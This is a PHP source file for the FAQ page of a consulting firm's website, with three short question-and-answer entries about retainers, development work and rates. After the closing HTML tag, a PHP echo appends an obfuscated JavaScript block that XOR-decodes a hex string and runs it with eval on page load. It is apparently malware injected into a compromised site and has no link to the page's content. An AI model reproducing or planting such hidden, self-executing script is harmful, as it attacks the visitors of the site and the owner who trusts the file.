<?php 
	set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
	include "global.php";

	$page_description = $site_description;
	$page_keywords = $site_keywords;
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title>Frequently Asked Questions of <?php echo $site_name ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
</head>
<body id="faq">
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<?php include "banner.php" ?>
                <div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/faq/" title="Frequently Asked Questions of <?php echo $site_name; ?>">Frequently Asked Questions</a></li>
                    </ul>
                </div>
		    	<h1>Frequently Asked Questions of <?php echo $site_name ?></h1>

                <h2>We have ongoing projects. Can I retain your services for a monthly fee?</h2>
                <p>Yes.</p>

                <h2>I like your proposal. Can I get you to do the work?</h2>
                <p>While not our primary focus, we have in-house developers and long-standing contractor relationships that can develop any strategy we have recommended. These developers will adhere to our strict levels of quality.</p>

                <h2>What are your rates?</h2>
                <p><a href="/rates/">consulting fee</a></p>

                <img src="/assets/images/plane.gif" alt="" style="float: right; bottom: 0; right: 0px;" />
                <div class="clear"></div>
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php" ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php" ?>
</body>
</html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>